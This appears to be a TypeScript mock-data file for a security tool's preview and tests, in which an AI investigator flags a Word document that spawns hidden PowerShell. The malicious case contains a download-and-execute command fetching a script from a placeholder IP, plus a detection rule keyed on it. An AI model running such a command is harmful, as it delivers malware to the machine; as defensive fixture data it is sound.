import type { GuardAsk, GuardCase, GuardView } from "../state/guard";

const started = Date.now();
const ago = (seconds: number) => new Date(started - seconds * 1000).toISOString();

const attack: GuardCase = {
  id: 12,
  opened_utc: ago(95),
  trigger: "office_browser_lolbin_spawn",
  trigger_summary: "WINWORD.EXE started powershell.exe",
  program: "powershell.exe",
  program_path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  command: "powershell.exe -w hidden -c IEX (New-Object Net.WebClient).DownloadString('203.0.113.44/u.ps1')",
  started_by: "WINWORD.EXE",
  pid: 9124,
  state: "harmful",
  frozen: true,
  ended: false,
  quarantined: false,
  locked: false,
  investigator: { provider: "claude", model: "claude-opus-5-6" },
  verdict: {
    verdict: "malicious",
    confidence: 97,
    headline: "A Word document tried to download and run hidden code",
    explanation:
      "The document Invoice_8841.docm made Word start PowerShell in a hidden window. PowerShell then fetched a script from an address this PC had never contacted, and set up a program named svchost.exe to start with Windows. Real invoices don't do this. End it, and don't open the document again.",
    cited: ["alert.4", "process_tree.1", "activity.1", "activity.2"],
  },
  facts: [
    { id: "alert.4", kind: "alert", label: "Command", value: "powershell.exe -w hidden -c IEX (New-Object Net.WebClient).DownloadString('203.0.113.44/u.ps1')" },
    { id: "process_tree.1", kind: "process_tree", label: "Started by", value: "WINWORD.EXE \"C:\\Users\\sam\\Downloads\\Invoice_8841.docm\"" },
    { id: "activity.1", kind: "activity", label: "Connection", value: "203.0.113.44 port 80, first time on this PC" },
    { id: "activity.2", kind: "activity", label: "File written", value: "C:\\Users\\sam\\AppData\\Roaming\\svchost.exe" },
  ],
  steps: [
    { at_utc: ago(95), text: "403 noticed it: WINWORD.EXE started powershell.exe" },
    { at_utc: ago(95), text: "Frozen while the AI checks it" },
    { at_utc: ago(93), text: "claude-opus-5-6 started to look at it" },
    { at_utc: ago(92), text: "The AI looked at the alert" },
    { at_utc: ago(92), text: "The AI looked at the processes around it" },
    { at_utc: ago(85), text: "The AI looked at what it did" },
    { at_utc: ago(76), text: "The AI says it is harmful" },
    { at_utc: ago(76), text: "It stays frozen" },
    { at_utc: ago(76), text: "Learned a rule from it, after testing it on 3,412 earlier program starts" },
  ],
};

const harmless: GuardCase = {
  ...attack,
  id: 11,
  opened_utc: ago(7600),
  trigger_summary: "A program that is not signed ran from Downloads",
  program: "photo-sorter-setup-2.4.1.exe",
  program_path: "C:\\Users\\sam\\Downloads\\photo-sorter-setup-2.4.1.exe",
  command: undefined,
  state: "harmless",
  frozen: false,
  ended: true,
  verdict: {
    verdict: "benign",
    confidence: 91,
    headline: "This installer updated Photo Sorter and did nothing else",
    explanation: "It only wrote files to Photo Sorter's own folder and made no connections. An earlier version ran on this PC four months ago without trouble.",
    cited: ["activity.1", "history.1"],
  },
  facts: [
    { id: "activity.1", kind: "activity", label: "Files written", value: "41 files, all in C:\\Users\\sam\\AppData\\Local\\Programs\\Photo Sorter" },
    { id: "history.1", kind: "history", label: "Earlier versions", value: "photo-sorter-setup-2.3.0.exe ran four months ago" },
  ],
  steps: [],
};

/** Made-up data for the browser preview and for tests. */
export class GuardMock {
  view: GuardView = {
    guard: {
      settings: { enabled: true, hold: true },
      ready: true,
      recorded_starts: 3412,
      cases: [structuredClone(attack), structuredClone(harmless)],
      rules: [
        {
          id: 3,
          case_id: 12,
          created_utc: ago(76),
          learned_from: "powershell.exe",
          conditions: { program: "powershell.exe", parent: "WINWORD.EXE", command_contains: ["DownloadString("] },
          tested_starts: 3412,
          stopped: 0,
        },
      ],
    },
    choice: { provider: "claude", model: "claude-opus-5-6" },
    missing: false,
    saved_keys: ["claude"],
    trouble: null,
    exam: null,
  };
  asked: GuardAsk[] = [];

  answer(ask: GuardAsk): unknown {
    this.asked.push(ask);
    const guard = this.view.guard;
    if (ask.action === "models") {
      return { models: ask.provider === "ollama" ? ["qwen3.5:9b"] : ["claude-opus-5-6", "claude-haiku-5-5"] };
    }
    if (ask.action === "case") {
      return guard?.cases.find((item) => item.id === ask.id);
    }
    if (ask.action === "set" && guard) {
      guard.settings = { enabled: ask.enabled, hold: ask.hold };
      guard.ready = ask.enabled;
    }
    if (ask.action === "decide" && guard) {
      const found = guard.cases.find((item) => item.id === ask.id)!;
      const states = { allow: "allowed", remove: "removed", check_again: "waiting" } as const;
      found.state = states[ask.decision];
      if (ask.decision !== "check_again") found.frozen = false;
    }
    if (ask.action === "forget" && guard) {
      guard.rules = guard.rules.filter((rule) => rule.id !== ask.rule);
    }
    if (ask.action === "forget_key") {
      this.view.saved_keys = this.view.saved_keys.filter((id) => id !== ask.provider);
      this.view.missing = this.view.choice?.provider === ask.provider;
    }
    if (ask.action === "use") {
      this.view.exam = {
        choice: { provider: ask.provider, model: ask.model },
        running: true,
        passed: false,
        answers: [],
        trouble: null,
      };
    }
    return structuredClone(this.view);
  }
}

export const guardMock = new GuardMock();
